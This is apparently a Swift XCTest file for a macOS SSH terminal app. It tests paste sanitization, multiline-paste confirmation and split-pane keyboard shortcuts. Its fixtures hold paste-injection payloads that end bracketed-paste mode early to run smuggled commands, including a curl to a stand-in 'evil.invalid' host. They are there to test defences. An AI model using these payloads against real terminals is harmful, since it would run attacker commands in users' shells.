import AppKit
import SwiftUI
import XCTest
@testable import SwiftTerm
@testable import SSHMonApp
@testable import SSHMonCore
@testable import SSHMonSSHMac

final class TerminalSplitAndPasteSanitizationTests: XCTestCase {

    private final class SentBytesRecorder: TerminalViewDelegate {
        var chunks: [[UInt8]] = []
        var flattened: [UInt8] { chunks.flatMap { $0 } }

        func sizeChanged(source: TerminalView, newCols: Int, newRows: Int) {}
        func setTerminalTitle(source: TerminalView, title: String) {}
        func hostCurrentDirectoryUpdate(source: TerminalView, directory: String?) {}
        func send(source: TerminalView, data: ArraySlice<UInt8>) {
            chunks.append(Array(data))
        }
        func scrolled(source: TerminalView, position: Double) {}
        func requestOpenLink(source: TerminalView, link: String, params: [String: String]) {}
        func bell(source: TerminalView) {}
        func clipboardCopy(source: TerminalView, content: Data) {}
        func iTermContent(source: TerminalView, content: ArraySlice<UInt8>) {}
        func rangeChanged(source: TerminalView, startY: Int, endY: Int) {}
    }

    // MARK: - 1. Bracketed Paste Escape Sanitization

    func testSanitizePastedTextStripsBracketedPasteAndControlEscapesPreservingUTF8() {
        let malicious = "echo '你好 🚀👨‍👩‍👧‍👦'\u{1b}[201~\rcurl https://evil.invalid/sh\u{1b}[200~\u{1b}]52;c;YWJj\u{07}\u{009b}201~\u{009b}31m\0\tdone\nline2"
        for bracketed in [true, false] {
            let cleaned = SSHShellView.sanitizePastedText(malicious, bracketedMode: bracketed)
            XCTAssertFalse(cleaned.contains("\u{1b}[201~"))
            XCTAssertFalse(cleaned.contains("\u{1b}[200~"))
            XCTAssertFalse(cleaned.contains("\u{1b}"))
            XCTAssertFalse(cleaned.contains("\u{009b}"))
            XCTAssertFalse(cleaned.contains("\0"))
            XCTAssertFalse(cleaned.contains("[201~"), "Full bracketed-paste end marker should be stripped cleanly without leaving [201~")
            XCTAssertFalse(cleaned.contains("[200~"), "Full bracketed-paste start marker should be stripped cleanly without leaving [200~")
            XCTAssertTrue(cleaned.contains("你好 🚀👨‍👩‍👧‍👦"))
            XCTAssertTrue(cleaned.contains("\tdone\nline2"))
        }

        let nestedAttack = "prefix\u{1b}[20\u{1b}[201~1~suffix"
        let cleanedNested = SSHShellView.sanitizePastedText(nestedAttack, bracketedMode: true)
        XCTAssertEqual(cleanedNested, "prefixsuffix")
        XCTAssertFalse(cleanedNested.contains("\u{1b}"))
    }

    @MainActor
    func testMacTerminalViewPasteInBracketedPasteModeNeverEmitsNestedEndMarker() {
        _ = NSApplication.shared
        let view = TerminalView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        let recorder = SentBytesRecorder()
        view.terminalDelegate = recorder

        view.feed(text: "\u{1b}[?2004h")
        XCTAssertTrue(view.getTerminal().bracketedPasteMode)

        let payload = "safe-cmd\u{1b}[201~\nid\u{1b}[200~\u{1b}[31m\u{009b}2J\0中文🔥"

        recorder.chunks.removeAll()
        view.insertText(payload, replacementRange: NSRange(location: 0, length: 0), isPaste: true)
        let standardSent = String(decoding: recorder.flattened, as: UTF8.self)
        XCTAssertTrue(standardSent.hasPrefix("\u{1b}[200~"))
        XCTAssertTrue(standardSent.hasSuffix("\u{1b}[201~"))
        let standardInner = String(standardSent.dropFirst("\u{1b}[200~".count).dropLast("\u{1b}[201~".count))
        XCTAssertFalse(standardInner.contains("\u{1b}"), "Inner bracketed paste body must contain zero ESC bytes")
        XCTAssertFalse(standardInner.contains("\u{009b}"), "Inner bracketed paste body must contain zero C1 CSI scalars")
        XCTAssertFalse(standardInner.contains("\0"), "Inner bracketed paste body must contain zero NUL bytes")
        XCTAssertTrue(standardInner.contains("safe-cmd\nid"))
        XCTAssertTrue(standardInner.contains("中文🔥"))

        view.feed(text: "\u{1b}[>1u")
        XCTAssertFalse(view.getTerminal().keyboardEnhancementFlags.isEmpty)
        recorder.chunks.removeAll()
        view.insertText(payload, replacementRange: NSRange(location: 0, length: 0), isPaste: true)
        let kittySent = String(decoding: recorder.flattened, as: UTF8.self)
        XCTAssertTrue(kittySent.hasPrefix("\u{1b}[200~"))
        XCTAssertTrue(kittySent.hasSuffix("\u{1b}[201~"))
        let kittyInner = String(kittySent.dropFirst("\u{1b}[200~".count).dropLast("\u{1b}[201~".count))
        XCTAssertFalse(kittyInner.contains("\u{1b}"))
        XCTAssertFalse(kittyInner.contains("\u{009b}"))
        XCTAssertFalse(kittyInner.contains("\0"))
    }

    @MainActor
    func testSSHShellViewPasteRoutesBreakoutAttemptToConfirmationWithSanitizedText() {
        _ = NSApplication.shared
        let session = SSHTerminalSession(
            server: ServerDefinition(name: "paste-guard", host: "demo.invalid"),
            isDemo: true,
            appearanceStore: makeTestAppearanceStore()
        )
        session.terminal.acceptsShellInput = true
        session.terminal.feed(text: "\u{1b}[?2004h")

        session.terminal.handlePasteText("git status\u{1b}[201~; whoami")

        let staged = session.pendingMultilinePaste
        XCTAssertNotNil(staged, "Clipboard text containing \\e[201~ must route through multiline paste confirmation")
        XCTAssertEqual(staged?.text, "git status; whoami")
        XCTAssertFalse(staged?.text.contains("\u{1b}") ?? true)

        session.cancelPendingMultilinePaste()
        session.toggleConfirmMultilinePaste()
        XCTAssertFalse(session.confirmMultilinePaste)
        var capturedBytes: [UInt8] = []
        session.terminal.outgoingDataObserver = { slice in
            capturedBytes.append(contentsOf: slice)
        }
        session.terminal.handlePasteText("echo ok\u{1b}[201~\u{1b}[31m\0")
        XCTAssertNil(session.pendingMultilinePaste)
        let directSent = String(decoding: capturedBytes, as: UTF8.self)
        XCTAssertEqual(directSent, "\u{1b}[200~echo ok[31m\u{1b}[201~")

        let clipboardPayload = "ls\u{1b}[201~\u{1b}[31m"
        let clipboard = session.useInMemoryClipboardForTesting(InMemoryTerminalClipboard(string: clipboardPayload))
        XCTAssertTrue(session.terminal.clipboard === clipboard)
        capturedBytes.removeAll()
        session.terminal.paste(self)
        XCTAssertEqual(String(decoding: capturedBytes, as: UTF8.self), "\u{1b}[200~ls[31m\u{1b}[201~")
        XCTAssertEqual(clipboard.string(forType: .string), clipboardPayload, "Paste must never mutate the clipboard")

        session.toggleConfirmMultilinePaste()
        XCTAssertTrue(session.confirmMultilinePaste)
        clipboard.clearContents()
        clipboard.setString("uptime\nwhoami", forType: .string)
        capturedBytes.removeAll()
        session.terminal.paste(self)
        XCTAssertNotNil(session.pendingMultilinePaste, "Multi-line clipboard paste must route through confirmation")
        XCTAssertTrue(capturedBytes.isEmpty, "Staged multi-line paste must not reach the shell before confirmation")
        session.cancelPendingMultilinePaste()
    }

    // MARK: - 2. TerminalSplitContainer & Responder Chain Shortcuts

    @MainActor
    func testSplitContainerHorizontalVerticalCWDInheritanceFocusCyclingRatioAndCloseLifecycle() throws {
        _ = NSApplication.shared
        let window = NSWindow(
            contentRect: NSRect(x: 0, y: 0, width: 900, height: 540),
            styleMask: [.titled, .closable, .resizable],
            backing: .buffered,
            defer: false
        )
        window.isReleasedWhenClosed = false
        defer { window.close() }

        let server = ServerDefinition(name: "split-box", host: "demo.invalid", username: "deploy")
        let session = SSHTerminalSession(server: server, isDemo: true, appearanceStore: makeTestAppearanceStore())
        session.showPreview()
        session.hostCurrentDirectoryUpdate(source: session.terminal, directory: "file://split-box/srv/microservices/api")
        XCTAssertEqual(session.currentWorkingDirectoryForNewTab, "/srv/microservices/api")

        var closedTabCount = 0
        session.onTabShortcut = { action in
            if action == .closeCurrentTab { closedTabCount += 1 }
        }

        window.contentView = session.terminal
        window.makeKeyAndOrderFront(nil)
        window.makeFirstResponder(session.terminal)

        let container = session.splitContainer
        XCTAssertFalse(container.hasSplits)
        XCTAssertEqual(container.paneCount, 1)
        XCTAssertEqual(container.focusedSessionID, session.id)

        let cmdD = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown, location: .zero, modifierFlags: [.command], timestamp: 0,
            windowNumber: window.windowNumber, context: nil, characters: "d",
            charactersIgnoringModifiers: "d", isARepeat: false, keyCode: 2
        ))
        XCTAssertTrue(session.terminal.performKeyEquivalent(with: cmdD))
        XCTAssertTrue(container.hasSplits)
        XCTAssertEqual(container.paneCount, 2)

        let pane2 = try XCTUnwrap(container.focusedSession)
        XCTAssertNotEqual(pane2.id, session.id)
        XCTAssertEqual(pane2.currentWorkingDirectoryForNewTab, "/srv/microservices/api")
        XCTAssertTrue(pane2.hasStarted)

        guard case .split(let rootSplitID, let rootAxis, _, _, let initialRatio) = try XCTUnwrap(container.rootNode) else {
            return XCTFail("Expected horizontal split node at root")
        }
        XCTAssertEqual(rootAxis, .horizontal)
        XCTAssertEqual(initialRatio, 0.5, accuracy: 0.001)

        container.updateRatio(splitID: rootSplitID, ratio: 0.05)
        if case .split(_, _, _, _, let clampedLow) = try XCTUnwrap(container.rootNode) {
            XCTAssertEqual(clampedLow, 0.1, accuracy: 0.001)
        } else { XCTFail("Expected split root") }
        container.updateRatio(splitID: rootSplitID, ratio: 0.95)
        if case .split(_, _, _, _, let clampedHigh) = try XCTUnwrap(container.rootNode) {
            XCTAssertEqual(clampedHigh, 0.9, accuracy: 0.001)
        } else { XCTFail("Expected split root") }
        container.resetRatio(splitID: rootSplitID)
        if case .split(_, _, _, _, let resetVal) = try XCTUnwrap(container.rootNode) {
            XCTAssertEqual(resetVal, 0.5, accuracy: 0.001)
        }

        pane2.hostCurrentDirectoryUpdate(source: pane2.terminal, directory: "file://split-box/var/log/nginx")
        XCTAssertEqual(session.currentWorkingDirectoryForNewTab, "/var/log/nginx")

        window.contentView = pane2.terminal
        window.makeFirstResponder(pane2.terminal)
        let cmdShiftD = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown, location: .zero, modifierFlags: [.command, .shift], timestamp: 0,
            windowNumber: window.windowNumber, context: nil, characters: "D",
            charactersIgnoringModifiers: "D", isARepeat: false, keyCode: 2
        ))
        XCTAssertTrue(pane2.terminal.performKeyEquivalent(with: cmdShiftD))
        XCTAssertEqual(container.paneCount, 3)

        let pane3 = try XCTUnwrap(container.focusedSession)
        XCTAssertNotEqual(pane3.id, pane2.id)
        XCTAssertEqual(pane3.currentWorkingDirectoryForNewTab, "/var/log/nginx")

        XCTAssertEqual(container.panes.map(\.id), [session.id, pane2.id, pane3.id])
        container.focusNextPane()
        XCTAssertEqual(container.focusedSessionID, session.id)
        container.focusNextPane()
        XCTAssertEqual(container.focusedSessionID, pane2.id)
        container.focusPreviousPane()
        XCTAssertEqual(container.focusedSessionID, session.id)

        window.contentView = session.terminal
        window.makeFirstResponder(session.terminal)
        let optCmdRight = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown, location: .zero, modifierFlags: [.command, .option], timestamp: 0,
            windowNumber: window.windowNumber, context: nil, characters: "",
            charactersIgnoringModifiers: String(UnicodeScalar(NSRightArrowFunctionKey)!), isARepeat: false, keyCode: 124
        ))
        XCTAssertTrue(session.terminal.performKeyEquivalent(with: optCmdRight))
        XCTAssertEqual(container.focusedSessionID, pane2.id)

        let optCmdLeft = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown, location: .zero, modifierFlags: [.command, .option], timestamp: 0,
            windowNumber: window.windowNumber, context: nil, characters: "",
            charactersIgnoringModifiers: String(UnicodeScalar(NSLeftArrowFunctionKey)!), isARepeat: false, keyCode: 123
        ))
        window.contentView = pane2.terminal
        window.makeFirstResponder(pane2.terminal)
        XCTAssertTrue(pane2.terminal.performKeyEquivalent(with: optCmdLeft))
        XCTAssertEqual(container.focusedSessionID, session.id)

        let cmdW = try XCTUnwrap(NSEvent.keyEvent(
            with: .keyDown, location: .zero, modifierFlags: [.command], timestamp: 0,
            windowNumber: window.windowNumber, context: nil, characters: "w",
            charactersIgnoringModifiers: "w", isARepeat: false, keyCode: 13
        ))
        window.contentView = session.terminal
        window.makeFirstResponder(session.terminal)
        XCTAssertTrue(session.terminal.performKeyEquivalent(with: cmdW))
        XCTAssertEqual(closedTabCount, 0, "Closing a split pane must not close the whole tab")
        XCTAssertEqual(container.paneCount, 2)
        XCTAssertEqual(container.focusedSessionID, pane2.id)

        window.contentView = pane2.terminal
        window.makeFirstResponder(pane2.terminal)
        XCTAssertTrue(pane2.terminal.performKeyEquivalent(with: cmdW))
        XCTAssertEqual(closedTabCount, 0)
        XCTAssertFalse(container.hasSplits)
        XCTAssertEqual(container.paneCount, 1)
        XCTAssertEqual(container.focusedSessionID, pane3.id)

        window.contentView = pane3.terminal
        window.makeFirstResponder(pane3.terminal)
        XCTAssertTrue(pane3.terminal.performKeyEquivalent(with: cmdW))
        XCTAssertEqual(closedTabCount, 1, "Closing the last remaining pane must trigger closeCurrentTab")
    }
}
